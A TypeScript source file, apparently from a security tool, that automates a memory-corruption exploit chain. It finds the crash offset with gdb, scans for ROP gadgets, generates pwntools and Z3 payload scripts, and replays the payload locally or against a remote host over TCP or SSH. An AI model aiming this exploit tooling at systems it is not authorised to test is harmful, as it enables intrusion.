import path from 'node:path';
import { findCrashOffset, type CrashTriageResult } from './crashTriage.ts';
import {
  buildPwnToolMatrix,
  listGadgets,
  runBinaryLocal,
  runPwntoolsScript,
  runSolveConstraints,
  triageBinaryPwn,
  type GadgetScanResult,
  type PwnTriageReport,
  type PwnToolAvailability,
  type PythonRunnerResult,
  type RunBinaryResult,
} from './pwnBridge.ts';
import { replayExploitRemote, type RemoteSessionResult } from './remoteTarget.ts';

export interface ExploitChainOptions {
  binaryPath: string;
  mode?: 'stdin' | 'argv';
  input?: string;
  cyclicLength?: number;
  remote?: string;
  expect?: string;
  timeoutMs?: number;
  maxGadgets?: number;
  executePwntools?: boolean;
  executeZ3?: boolean;
  sshUser?: string;
  sshKeyPath?: string;
  sshCommand?: string;
}

export interface ExploitChainStep {
  id: string;
  label: string;
  status: 'done' | 'failed' | 'skipped' | 'inconclusive';
  detail: string;
}

export interface ExploitChainReport {
  binaryPath: string;
  mode: 'stdin' | 'argv';
  generatedAt: string;
  verdict:
    | 'exploitable_rip_control'
    | 'controlled_register'
    | 'crash_only'
    | 'no_crash'
    | 'gdb_unavailable'
    | 'inconclusive';
  exploitability: string;
  triage: PwnTriageReport;
  crash: CrashTriageResult;
  gadgets: GadgetScanResult;
  tools: { tools: PwnToolAvailability[]; readyForPwn: boolean };
  proof: {
    local?: RunBinaryResult;
    localSummary: string;
    remote?: RemoteSessionResult;
    remoteSummary?: string;
    pwntoolsRun?: PythonRunnerResult & { mode: string };
    z3Run?: PythonRunnerResult & { kind: string };
  };
  scripts: {
    pwntools: string;
    z3?: string;
  };
  steps: ExploitChainStep[];
  limitations: string[];
}

function buildPwntoolsScript(params: {
  binaryPath: string;
  mode: 'stdin' | 'argv';
  offset: number | null;
  gadgets: GadgetScanResult;
  remote?: string;
  expect?: string;
  pie: boolean;
  canary: boolean;
}): string {
  const offset = params.offset ?? 0;
  const popRdi = params.gadgets.gadgets.find((g) => /pop rdi\s*;\s*ret/i.test(g.instruction))?.address;
  const ret = params.gadgets.gadgets.find((g) => /^ret$/i.test(g.instruction.trim()))?.address;
  const lines: string[] = [];
  lines.push('#!/usr/bin/env python3');
  lines.push('# Script de preuve généré par Jedi — à adapter (adresses PIE/canary) avant usage réel.');
  lines.push('from pwn import *');
  lines.push('');
  lines.push('context.binary = elf = ELF(JEDI_TARGET, checksec=False)');
  lines.push('context.log_level = "info"');
  lines.push('');
  lines.push(`OFFSET = ${offset}`);
  if (params.pie) {
    lines.push('# PIE actif : renseigner une fuite ou utiliser un runtime leak avant de fixer les adresses.');
  }
  if (params.canary) {
    lines.push('# Canary présent : renseigner le canary (fuite) avant de déborder le saved RIP.');
  }
  lines.push(`MODE = ${JSON.stringify(params.mode)}`);
  lines.push('def start():');
  lines.push('    if JEDI_MODE == "remote" and JEDI_REMOTE_HOST:');
  lines.push('        return remote(JEDI_REMOTE_HOST, JEDI_REMOTE_PORT)');
  lines.push('    if MODE == "argv":');
  lines.push('        return process([elf.path, payload])');
  lines.push('    return process(elf.path)');
  lines.push('');
  lines.push('def build_payload(padding=b"A"):');
  if (popRdi) {
    lines.push(`    POP_RDI = ${popRdi}`);
    lines.push('    # Exemple ret2libc / appel de fonction: remplacer WIN par l\'adresse cible (plt win, system...).');
    lines.push('    # payload = flat({OFFSET: [POP_RDI, elf.got["read"], elf.plt.get("system", 0)]})');
  } else {
    lines.push('    # Aucun gadget pop rdi ; ret catalogué : adapter la chaîne ROP.');
  }
  lines.push('    if OFFSET <= 0:');
  lines.push('        raise SystemExit("OFFSET inconnu : lancer find_crash_offset / gdb avant d\'exploiter.")');
  lines.push('    payload = padding * OFFSET + p64(0xdeadbeef)');
  lines.push('    return payload');
  lines.push('');
  lines.push('if __name__ == "__main__":');
  lines.push('    payload = build_payload()');
  lines.push('    if JEDI_MODE == "gdb":');
  lines.push('        p = gdb.debug(elf.path, gdbscript="c")');
  lines.push('    else:');
  lines.push('        p = start()');
  lines.push('    if MODE == "stdin":');
  lines.push('        p.send(payload)');
  lines.push('    if JEDI_MODE == "remote" and JEDI_REMOTE_HOST:');
  lines.push('        data = p.recv(timeout=2)');
  lines.push('        print(data)');
  lines.push('    else:');
  lines.push('        print(p.recvall(timeout=2))');
  lines.push('    p.close()');
  return lines.join('\n') + '\n';
}

function buildZ3Script(offset: number): string {
  return [
    '# Modèle Z3 généré par Jedi : synthèse d\'un padding imprimable avant l\'adresse cible à OFFSET.',
    'import struct',
    'from z3 import *',
    'OFFSET = ' + String(offset),
    'TARGET = 0x401234  # remplacer par l\'adresse cible (win / system / one_gadget)',
    'pad = [BitVec(f"p{i}", 8) for i in range(OFFSET)]',
    's = Solver()',
    'for b in pad:',
    '    s.add(b >= 0x20, b <= 0x7e)',
    '    s.add(b != 0x0a, b != 0x0d, b != 0x20)',
    'if s.check() == sat:',
    '    m = s.model()',
    '    padding = bytes(m.eval(b).as_long() for b in pad)',
    '    payload = padding + struct.pack("<Q", TARGET)',
    '    print("PAYLOAD_HEX=" + payload.hex())',
    'else:',
    '    print("UNSAT")',
  ].join('\n') + '\n';
}

/**
 * Orchestrates an end-to-end exploit-chain proof: pwn triage → gdb cyclic crash
 * offset → ROP gadget discovery → generated pwntools/z3 scripts → local crash
 * replay (and remote replay when provided) → consolidated verdict with evidence.
 * Never fabricates results: skipped or unavailable steps are reported honestly.
 */
export async function runExploitChainProof(options: ExploitChainOptions): Promise<ExploitChainReport> {
  const resolved = path.resolve(options.binaryPath);
  const mode = options.mode ?? 'stdin';
  const steps: ExploitChainStep[] = [];
  const limitations: string[] = [];

  const triage = await triageBinaryPwn(resolved);
  steps.push({
    id: 'triage',
    label: 'Triage pwn (checksec/ldd/seccomp/glibc)',
    status: 'done',
    detail: `PIE=${triage.securityFlags.pie} NX=${triage.securityFlags.nx} Canary=${triage.securityFlags.canary} RELRO=${triage.securityFlags.relro}`,
  });

  let crashError: string | undefined;
  const [crash, gadgets, tools] = await Promise.all([
    findCrashOffset({
      binaryPath: resolved,
      mode,
      input: options.input,
      cyclicLength: options.cyclicLength,
      timeoutMs: options.timeoutMs,
    }).catch((err): CrashTriageResult => {
      crashError = err instanceof Error ? err.message : String(err);
      return {
        binaryPath: resolved,
        mode,
        inputLength: 0,
        signal: null,
        exitCode: null,
        timedOut: false,
        registers: {},
        registerOffsets: {},
        controlledRegisters: [],
        maxCyclicOffset: null,
        savedRipOffset: null,
        faultType: 'unknown',
        stackFrames: [],
        stackHash: '',
        stackSmashing: false,
        ripControlled: false,
        verdict: 'gdb_unavailable',
        exploitability: `Échec triage crash : ${crashError}`,
        gdbUsed: false,
      };
    }),
    listGadgets({ binaryPath: resolved, maxGadgets: options.maxGadgets ?? 60 }),
    buildPwnToolMatrix(),
  ]);
  if (crashError) limitations.push(`Triage gdb en erreur : ${crashError}`);

  steps.push({
    id: 'crash',
    label: 'Triage crash gdb + offset cyclique',
    status:
      crash.verdict === 'gdb_unavailable' || crash.verdict === 'no_crash'
        ? 'inconclusive'
        : 'done',
    detail:
      crash.verdict === 'no_crash'
        ? 'Aucun crash déclenché avec l’entrée fournie/cyclique.'
        : `verdict=${crash.verdict} signal=${crash.signal ?? 'n/a'} savedRipOffset=${crash.savedRipOffset ?? 'n/a'} maxCyclicOffset=${crash.maxCyclicOffset ?? 'n/a'}`,
  });
  if (crash.verdict === 'gdb_unavailable') {
    limitations.push('gdb indisponible : offset RIP non mesuré, seule l’exécution directe est fiable.');
  }

  steps.push({
    id: 'gadgets',
    label: `Gadgets ROP (${gadgets.backend})`,
    status: gadgets.totalFound > 0 ? 'done' : 'inconclusive',
    detail: `${gadgets.totalFound} gadget(s)${gadgets.note ? ` — ${gadgets.note.slice(0, 140)}` : ''}`,
  });
  if (gadgets.backend === 'builtin-scan') {
    limitations.push('ROPgadget/ropper absents : scan ROP intégré limité (x86-64).');
  }

  const offset = crash.savedRipOffset ?? crash.maxCyclicOffset ?? null;
  const pwntoolsScript = buildPwntoolsScript({
    binaryPath: resolved,
    mode,
    offset,
    gadgets,
    remote: options.remote,
    expect: options.expect,
    pie: triage.securityFlags.pie,
    canary: triage.securityFlags.canary,
  });
  const z3Script = offset !== null && offset > 0 ? buildZ3Script(offset) : undefined;

  // Local proof: replay the exact crashing input through runBinaryLocal.
  const proofInput = options.input !== undefined ? options.input : undefined;
  let localProof: RunBinaryResult | undefined;
  let localSummary = 'Non exécuté.';
  if (proofInput !== undefined) {
    localProof = await runBinaryLocal({
      binaryPath: resolved,
      mode,
      stdin: mode === 'stdin' ? proofInput : undefined,
      argv: mode === 'argv' ? [proofInput] : undefined,
      timeoutMs: Math.min(options.timeoutMs ?? 5000, 8000),
    });
    const crashed = localProof.signal !== null || (localProof.exitCode !== null && localProof.exitCode !== 0 && localProof.exitCode >= 128);
    localSummary = crashed
      ? `Crash reproduit hors gdb (signal=${localProof.signal ?? 'n/a'}, exit=${localProof.exitCode ?? 'n/a'}).`
      : `Exécution locale sans crash (exit=${localProof.exitCode ?? 'n/a'}, signal=${localProof.signal ?? 'n/a'}).`;
    steps.push({
      id: 'local-proof',
      label: 'Rejeu local de l’entrée (hors gdb)',
      status: crashed ? 'done' : 'inconclusive',
      detail: localSummary,
    });
  } else if (crash.verdict !== 'no_crash' && crash.verdict !== 'gdb_unavailable') {
    // Use the cyclic pattern as a crashing input when user did not provide one
    const cyclicInput = crash.inputLength > 0 ? 'A'.repeat(crash.inputLength) : undefined;
    if (cyclicInput) {
      localProof = await runBinaryLocal({
        binaryPath: resolved,
        mode,
        stdin: mode === 'stdin' ? cyclicInput : undefined,
        argv: mode === 'argv' ? [cyclicInput] : undefined,
        timeoutMs: Math.min(options.timeoutMs ?? 5000, 8000),
      });
      localSummary = `Rejeu d’un padding synthétique (pas l’entrée cyclique exacte) : exit=${localProof.exitCode ?? 'n/a'}, signal=${localProof.signal ?? 'n/a'}.`;
      steps.push({
        id: 'local-proof',
        label: 'Rejeu local synthétique',
        status: localProof.signal ? 'done' : 'inconclusive',
        detail: localSummary,
      });
    }
  }

  let remoteProof: RemoteSessionResult | undefined;
  let remoteSummary: string | undefined;
  if (options.remote) {
    try {
      const payload = proofInput ?? (mode === 'stdin' ? 'A'.repeat(crash.inputLength || 64) : 'A'.repeat(crash.inputLength || 64));
      remoteProof = await replayExploitRemote({
        remote: options.remote,
        payload,
        expect: options.expect,
        timeoutMs: options.timeoutMs,
        sshUser: options.sshUser,
        sshKeyPath: options.sshKeyPath,
        sshCommand: options.sshCommand,
      });
      remoteSummary = remoteProof.connected
        ? `Session ${remoteProof.transport} établie : reçu ${remoteProof.receivedBytes} o${remoteProof.matchedExpect !== undefined ? `, expect=${remoteProof.matchedExpect}` : ''}.`
        : `Connexion distante échouée : ${remoteProof.error ?? 'inconnu'}.`;
      steps.push({
        id: 'remote-proof',
        label: `Rejeu distant (${remoteProof.transport})`,
        status: remoteProof.connected && (options.expect ? remoteProof.matchedExpect === true : true) ? 'done' : 'failed',
        detail: remoteSummary,
      });
    } catch (err) {
      remoteSummary = `Erreur cible distante : ${err instanceof Error ? err.message : String(err)}`;
      limitations.push(remoteSummary);
      steps.push({ id: 'remote-proof', label: 'Rejeu distant', status: 'failed', detail: remoteSummary });
    }
  } else {
    steps.push({ id: 'remote-proof', label: 'Rejeu distant', status: 'skipped', detail: 'Aucune cible --remote fournie.' });
  }

  let pwntoolsRun: (PythonRunnerResult & { mode: string }) | undefined;
  if (options.executePwntools) {
    pwntoolsRun = await runPwntoolsScript({
      script: pwntoolsScript,
      binaryPath: resolved,
      mode: 'local',
      isolateNetwork: true,
      timeoutMs: 10_000,
    }).catch(() => undefined);
    steps.push({
      id: 'pwntools-run',
      label: 'Exécution script pwntools généré',
      status: pwntoolsRun?.ok ? 'done' : 'inconclusive',
      detail: pwntoolsRun
        ? `exit=${pwntoolsRun.exitCode} (${pwntoolsRun.stderr.slice(0, 120) || 'ok'})`
        : 'pwntools indisponible dans l’environnement Python courant.',
    });
    if (pwntoolsRun && !pwntoolsRun.ok) {
      limitations.push('Script pwntools non exécuté avec succès (module pwntools probablement absent sur l’hôte).');
    }
  } else {
    steps.push({ id: 'pwntools-run', label: 'Exécution script pwntools généré', status: 'skipped', detail: 'Utilisez --run-script pour l’exécuter.' });
  }

  let z3Run: (PythonRunnerResult & { kind: string }) | undefined;
  if (options.executeZ3 && z3Script) {
    z3Run = await runSolveConstraints({ script: z3Script, kind: 'z3', timeoutMs: 10_000 }).catch(() => undefined);
    steps.push({
      id: 'z3-run',
      label: 'Exécution modèle Z3 généré',
      status: z3Run?.ok ? 'done' : 'inconclusive',
      detail: z3Run ? `exit=${z3Run.exitCode} ${z3Run.stdout.slice(0, 80)}` : 'z3 indisponible.',
    });
  }

  let verdict: ExploitChainReport['verdict'];
  if (crash.verdict === 'gdb_unavailable') verdict = 'gdb_unavailable';
  else if (crash.ripControlled || (crash.savedRipOffset !== null && crash.savedRipOffset !== undefined)) verdict = 'exploitable_rip_control';
  else if (crash.controlledRegisters.length > 0) verdict = 'controlled_register';
  else if (crash.verdict === 'no_crash') verdict = 'no_crash';
  else if (crash.signal) verdict = 'crash_only';
  else verdict = 'inconclusive';

  return {
    binaryPath: resolved,
    mode,
    generatedAt: new Date().toISOString(),
    verdict,
    exploitability:
      verdict === 'exploitable_rip_control'
        ? `Contrôle de RIP démontré à l’offset ${offset ?? '?'} (offset cyclique) — chaîne ROP/exploitation réalisable.`
        : verdict === 'controlled_register'
          ? `Registre(s) contrôlé(s) : ${crash.controlledRegisters.join(', ')} — exploitation potentielle selon le chemin d’appel.`
          : crash.exploitability,
    triage,
    crash,
    gadgets,
    tools,
    proof: {
      local: localProof,
      localSummary,
      remote: remoteProof,
      remoteSummary,
      pwntoolsRun,
      z3Run,
    },
    scripts: { pwntools: pwntoolsScript, z3: z3Script },
    steps,
    limitations,
  };
}
